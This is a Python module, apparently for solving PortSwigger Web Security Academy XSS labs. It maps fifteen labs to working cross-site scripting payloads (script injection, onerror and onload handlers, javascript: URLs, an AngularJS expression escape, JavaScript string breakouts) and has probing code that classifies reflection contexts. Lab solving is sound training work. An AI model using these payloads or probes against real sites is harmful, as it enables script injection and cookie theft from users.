"""Payloads for the labs written in plan/xss_portswigger.md.

The page decides the lab. The Academy URL is only used by the live checker
to open an instance. A request that matches none of these pages stays on the
catalog path.
"""

from __future__ import annotations

import re
from collections.abc import Callable
from dataclasses import dataclass
from typing import Literal
from urllib.parse import parse_qsl, urlencode, urljoin, urlsplit, urlunsplit

Gesture = Literal["load", "hover", "click_back", "click_author"]
Location = Literal["query", "form"]

# Characters that separate the reflected-search labs: quote, double quote,
# angle bracket, backslash, backtick, and a template expression.
SEARCH_PROBE = "zxq9'\"<\\`${"
COMMENT_PROBE = "zxq9<b>x"
WEBSITE_PROBE = "http://zxq9.example/"


@dataclass(frozen=True)
class LabSheetEntry:
    lab_id: str
    title: str
    academy_path: str
    parameter: str
    location: Location
    payload: str
    gesture: Gesture
    add_parameter: bool = False
    form_field: str = ""


LABS: tuple[LabSheetEntry, ...] = (
    LabSheetEntry(
        "reflected_html",
        "Reflected XSS into HTML context with nothing encoded",
        "/web-security/cross-site-scripting/reflected/lab-html-context-nothing-encoded",
        "search",
        "query",
        "<script>alert(1)</script>",
        "load",
    ),
    LabSheetEntry(
        "stored_html",
        "Stored XSS into HTML context with nothing encoded",
        "/web-security/cross-site-scripting/stored/lab-html-context-nothing-encoded",
        "comment",
        "form",
        "<script>alert(1)</script>",
        "load",
        form_field="comment",
    ),
    LabSheetEntry(
        "dom_document_write",
        "DOM XSS in document.write sink using source location.search",
        "/web-security/cross-site-scripting/dom-based/lab-document-write-sink",
        "search",
        "query",
        '"><svg onload=alert(1)>',
        "load",
    ),
    LabSheetEntry(
        "dom_innerhtml",
        "DOM XSS in innerHTML sink using source location.search",
        "/web-security/cross-site-scripting/dom-based/lab-innerhtml-sink",
        "search",
        "query",
        "<img src=1 onerror=alert(1)>",
        "load",
    ),
    LabSheetEntry(
        "jquery_href",
        "DOM XSS in jQuery anchor href attribute sink using location.search source",
        "/web-security/cross-site-scripting/dom-based/lab-jquery-href-attribute-sink",
        "returnPath",
        "query",
        "javascript:alert(document.cookie)",
        "click_back",
        add_parameter=True,
    ),
    LabSheetEntry(
        "attribute_angle",
        "Reflected XSS into attribute with angle brackets HTML-encoded",
        "/web-security/cross-site-scripting/contexts/lab-attribute-angle-brackets-html-encoded",
        "search",
        "query",
        '"onmouseover="alert(1)',
        "hover",
    ),
    LabSheetEntry(
        "stored_href",
        "Stored XSS into anchor href attribute with double quotes HTML-encoded",
        "/web-security/cross-site-scripting/contexts/lab-href-attribute-double-quotes-html-encoded",
        "website",
        "form",
        "javascript:alert(1)",
        "click_author",
        form_field="website",
    ),
    LabSheetEntry(
        "js_string_angle",
        "Reflected XSS into a JavaScript string with angle brackets HTML encoded",
        "/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-html-encoded",
        "search",
        "query",
        "'-alert(1)-'",
        "load",
    ),
    LabSheetEntry(
        "dom_select_storeid",
        "DOM XSS in document.write sink using source location.search inside a select element",
        "/web-security/cross-site-scripting/dom-based/lab-document-write-sink-inside-select-element",
        "storeId",
        "query",
        '"></select><img src=1 onerror=alert(1)>',
        "load",
        add_parameter=True,
    ),
    LabSheetEntry(
        "angular_expression",
        "DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded",
        "/web-security/cross-site-scripting/dom-based/lab-angularjs-expression",
        "search",
        "query",
        "{{$on.constructor('alert(1)')()}}",
        "load",
    ),
    LabSheetEntry(
        "reflected_dom",
        "Reflected DOM XSS",
        "/web-security/cross-site-scripting/dom-based/lab-dom-xss-reflected",
        "search",
        "query",
        '\\"-alert(1)}//',
        "load",
    ),
    LabSheetEntry(
        "stored_dom",
        "Stored DOM XSS",
        "/web-security/cross-site-scripting/dom-based/lab-dom-xss-stored",
        "comment",
        "form",
        "<><img src=1 onerror=alert(1)>",
        "load",
        form_field="comment",
    ),
    LabSheetEntry(
        "js_string_escaped_quote",
        "Reflected XSS into a JavaScript string with single quote and backslash escaped",
        "/web-security/cross-site-scripting/contexts/lab-javascript-string-single-quote-backslash-escaped",
        "search",
        "query",
        "</script><script>alert(1)</script>",
        "load",
    ),
    LabSheetEntry(
        "js_string_encoded_break",
        "Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped",
        "/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-double-quotes-encoded-single-quotes-escaped",
        "search",
        "query",
        "\\'-alert(1)//",
        "load",
    ),
    LabSheetEntry(
        "template_literal",
        "Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped",
        "/web-security/cross-site-scripting/contexts/lab-javascript-template-literal-angle-brackets-single-double-quotes-backslash-backticks-escaped",
        "search",
        "query",
        "${alert(1)}",
        "load",
    ),
)

_BY_ID = {item.lab_id: item for item in LABS}


def lab_by_id(lab_id: str) -> LabSheetEntry:
    return _BY_ID[lab_id]


def stored_comment_dom_excerpt(html: str) -> str | None:
    """Quote a script that loads stored comments after the document is sent.

    The comment text is fetched by the browser, so a probe marker is absent
    from the post page's HTTP body.
    """
    text = html or ""
    match = re.search(
        r"(?is)<script\b[^>]*>\s*(loadComments\s*\(\s*(['\"])[^'\"]+\2\s*\)\s*;?)\s*</script>",
        text,
    )
    if match is None:
        match = re.search(
            r"(?is)<script\b[^>]*\bsrc\s*=\s*(['\"])[^'\"]*loadComments[^'\"]*\1[^>]*>",
            text,
        )
    if match is None:
        return None
    return " ".join(match.group(0).split())[:500]


def dom_sink_parameters(html: str) -> list[str]:
    """Parameter names a page script reads from the URL and writes in the browser."""
    text = html or ""
    names: list[str] = []
    getter = re.compile(r"""\.get\(\s*(['"])([^'"]+)\1\s*\)""", re.IGNORECASE)
    source = re.compile(r"URLSearchParams|location\.search", re.IGNORECASE)
    sink = re.compile(
        r"document\.write|\.innerHTML|\.outerHTML|\beval\s*\(|\.attr\s*\(",
        re.IGNORECASE,
    )
    for match in re.finditer(r"(?is)<script\b([^>]*)>(.*?)</script>", text):
        body = match.group(2)
        if not body.strip() or not source.search(body) or not sink.search(body):
            continue
        for found in getter.findall(body):
            name = found[1]
            if name not in names:
                names.append(name)
    if "searchResults.js" in text and "search" not in names:
        names.append("search")
    return names


def dom_source_excerpt(html: str, parameter: str) -> str | None:
    """Script that reads this parameter from the URL and writes it in the browser.

    The value is often absent from the HTTP body. document.write and innerHTML
    sinks are inline. The search-results eval sink is the external script tag.
    """
    text = html or ""
    if not parameter:
        return None
    getter = re.compile(
        rf"""\.get\(\s*(['"]){re.escape(parameter)}\1\s*\)""",
        re.IGNORECASE,
    )
    source = re.compile(r"URLSearchParams|location\.search", re.IGNORECASE)
    sink = re.compile(
        r"document\.write|\.innerHTML|\.outerHTML|\beval\s*\(|\.attr\s*\(",
        re.IGNORECASE,
    )
    for match in re.finditer(r"(?is)<script\b([^>]*)>(.*?)</script>", text):
        attrs, body = match.group(1), match.group(2)
        if (
            body.strip()
            and source.search(body)
            and sink.search(body)
            and getter.search(body)
        ):
            return " ".join(body.split())[:700]
        src = re.search(r"""(?i)\bsrc\s*=\s*(['"])(.*?)\1""", attrs)
        if parameter == "search" and src and "searchResults.js" in src.group(2):
            return " ".join(match.group(0).split())[:500]
    return None


def hidden_added_parameter(html: str) -> LabSheetEntry | None:
    """A PortSwigger lab whose vulnerable parameter is named in the page script.

    Only the labs that add a query parameter the page does not show as a
    control: storeId inside the stock <select>, and returnPath on the feedback
    link. Other labs keep their visible search or form field.
    """
    found = match_static(html or "")
    if found is not None and found.add_parameter:
        return found
    return None


def match_static(html: str) -> LabSheetEntry | None:
    """Labs whose own script is already on the page, before any payload."""
    text = html or ""
    if "ng-app" in text or "angular_1-7" in text:
        return lab_by_id("angular_expression")
    if "searchResultsObj" in text or "searchResults.js" in text:
        return lab_by_id("reflected_dom")
    if "storeId" in text and "document.write" in text:
        return lab_by_id("dom_select_storeid")
    if "returnPath" in text and ("backLink" in text or ".attr" in text):
        return lab_by_id("jquery_href")
    if ".innerHTML" in text and "URLSearchParams" in text:
        return lab_by_id("dom_innerhtml")
    if (
        "document.write" in text
        and "URLSearchParams" in text
        and "var searchTerms" not in text
        and "storeId" not in text
    ):
        return lab_by_id("dom_document_write")
    if _first_bracket_replace(text):
        return lab_by_id("stored_dom")
    return None


def match_search_probe(html: str, probe: str = SEARCH_PROBE) -> LabSheetEntry | None:
    """Tell reflected search labs apart from one probe response."""
    found = match_static(html)
    if found is not None:
        return found
    script = _script_text(html)
    kind = _classify_script(script, probe)
    if kind is not None:
        return lab_by_id(kind)
    outside = _outside_script(html)
    if probe in outside:
        return lab_by_id("reflected_html")
    if _attribute_quote_break(outside, probe):
        return lab_by_id("attribute_angle")
    return None


def match_comment_render(
    html: str,
    comment: str = COMMENT_PROBE,
    website: str = WEBSITE_PROBE,
) -> LabSheetEntry | None:
    """Stored HTML reflects the comment. Stored href reflects the website."""
    if comment in (html or ""):
        return lab_by_id("stored_html")
    encoded = comment.replace("<", "&lt;").replace(">", "&gt;")
    website_in_href = f'href="{website}"' in html or f"href='{website}'" in html
    if website_in_href and encoded in html:
        return lab_by_id("stored_href")
    return None


def decide(
    static_html: str,
    search_html: str | None = None,
    comment_html: str | None = None,
) -> LabSheetEntry | None:
    found = match_static(static_html)
    if found is not None:
        return found
    if search_html:
        found = match_search_probe(search_html)
        if found is not None:
            return found
    if comment_html:
        return match_comment_render(comment_html)
    return None


def resolve_page(
    url: str,
    html: str,
    fetch: Callable[[str], str] | None = None,
    post_comment: Callable[[str, str, str], str] | None = None,
) -> LabSheetEntry | None:
    """Match one captured page. fetch/post_comment are used only when the page needs them."""
    page = html or ""
    if fetch is not None:
        page = page + "\n" + _same_origin_scripts(url, html or "", fetch)
    found = match_static(page)
    if found is not None:
        return found
    if fetch is not None and _has_control(html, "search"):
        probed = fetch(set_query_param(url, "search", SEARCH_PROBE))
        found = match_search_probe(probed)
        if found is not None:
            return found
    if (
        post_comment is not None
        and _has_control(html, "comment")
        and _has_control(html, "csrf")
    ):
        rendered = post_comment(html or "", COMMENT_PROBE, WEBSITE_PROBE)
        return match_comment_render(rendered)
    return None


def set_query_param(url: str, name: str, value: str) -> str:
    split = urlsplit(url)
    pairs = parse_qsl(split.query, keep_blank_values=True)
    updated: list[tuple[str, str]] = []
    replaced = False
    for key, current in pairs:
        if key == name and not replaced:
            updated.append((key, value))
            replaced = True
            continue
        updated.append((key, current))
    if not replaced:
        updated.append((name, value))
    return urlunsplit(split._replace(query=urlencode(updated)))


def hidden_value(html: str, name: str) -> str:
    match = re.search(rf'name="{re.escape(name)}"\s+value="([^"]*)"', html)
    if match is None:
        match = re.search(
            rf'value="([^"]*)"[^>]*name="{re.escape(name)}"',
            html,
        )
    return match.group(1) if match else ""


def blog_back_href(html: str) -> str | None:
    """Link on the comment confirmation page that renders the stored value.

    A blog page can also contain a home link with the same words. Prefer the
    link that returns to the post itself.
    """
    matches = [
        href
        for href, text in _anchors(html)
        if re.search(r"back to (the )?blog", text, re.IGNORECASE)
    ]
    if not matches:
        return None
    for href in matches:
        if "post" in href.lower():
            return href
    return matches[0]


def merge_cookie(cookie: str | None, set_cookie_headers: list[str]) -> str | None:
    """Keep the captured cookie and overlay names from Set-Cookie."""
    jar: dict[str, str] = {}
    if cookie:
        for part in cookie.split(";"):
            name, separator, value = part.strip().partition("=")
            if separator and name:
                jar[name] = value
    for raw in set_cookie_headers:
        pair = raw.split(";", 1)[0]
        name, separator, value = pair.strip().partition("=")
        if separator and name:
            jar[name] = value
    if not jar:
        return cookie
    return "; ".join(f"{name}={value}" for name, value in jar.items())


def _same_origin_scripts(url: str, html: str, fetch: Callable[[str], str]) -> str:
    origin = _origin_of(url)
    parts: list[str] = []
    for src in re.findall(r'(?i)<script[^>]+src=["\']([^"\']+)["\']', html):
        lowered = src.lower()
        if "labheader" in lowered or "jquery" in lowered or "angular" in lowered:
            continue
        absolute = urljoin(url, src)
        if _origin_of(absolute) != origin:
            continue
        try:
            script = fetch(absolute)
        except Exception:
            continue
        if "escapeHTML" in script or "&lt;" in script:
            parts.append(script)
    return "\n".join(parts)


def _has_control(html: str, name: str) -> bool:
    """Academy forms use name=search as well as name=\"search\"."""
    return bool(
        re.search(
            rf"(?i)\bname\s*=\s*[\"']?{re.escape(name)}\b",
            html or "",
        )
    )


def _origin_of(url: str) -> str:
    split = urlsplit(url)
    return f"{split.scheme}://{split.netloc}"


def _first_bracket_replace(html: str) -> bool:
    return bool(
        re.search(
            r"""\.replace\(\s*['"]<['"]\s*,\s*['"]&lt;['"]\s*\)""",
            html,
        )
    )


def _script_text(html: str) -> str:
    parts = re.findall(r"(?is)<script\b[^>]*>(.*?)</script>", html or "")
    return "\n".join(parts)


def _outside_script(html: str) -> str:
    return re.sub(r"(?is)<script\b[^>]*>.*?</script>", "", html or "")


def _anchors(html: str) -> list[tuple[str, str]]:
    pairs: list[tuple[str, str]] = []
    for match in re.finditer(
        r"(?is)<a\b[^>]*href\s*=\s*([\"'])(.*?)\1[^>]*>(.*?)</a>",
        html or "",
    ):
        text = re.sub(r"(?s)<[^>]+>", "", match.group(3))
        pairs.append((match.group(2), text))
    return pairs


def _classify_script(script: str, probe: str) -> str | None:
    prefix = probe[:4]
    if re.search(re.escape(prefix) + r"(?:\\u[0-9a-fA-F]{4})", script):
        return "template_literal"
    start = 0
    while True:
        index = script.find(prefix, start)
        if index < 0:
            return None
        # The tracker document.write sits after the reflected string and contains
        # a raw "<". That tag is not part of the reflection.
        end = script.find("document.write", index)
        if end < 0:
            end = index + 80
        window = script[index:end]
        escaped_quote = "\\'" in window
        raw_lt = "<" in window
        lt_entity = "&lt;" in window.lower() or "&#60;" in window
        if escaped_quote and raw_lt:
            return "js_string_escaped_quote"
        if escaped_quote and lt_entity and not raw_lt:
            return "js_string_encoded_break"
        if not escaped_quote and lt_entity and "'" in window:
            return "js_string_angle"
        start = index + len(prefix)


def _attribute_quote_break(outside: str, probe: str) -> bool:
    prefix = probe[:4]
    if f"=\"{prefix}'" not in outside and f"='{prefix}\"" not in outside:
        return False
    lowered = outside.lower()
    return "&lt;" in lowered or "&#60;" in lowered or "&#x3c;" in lowered
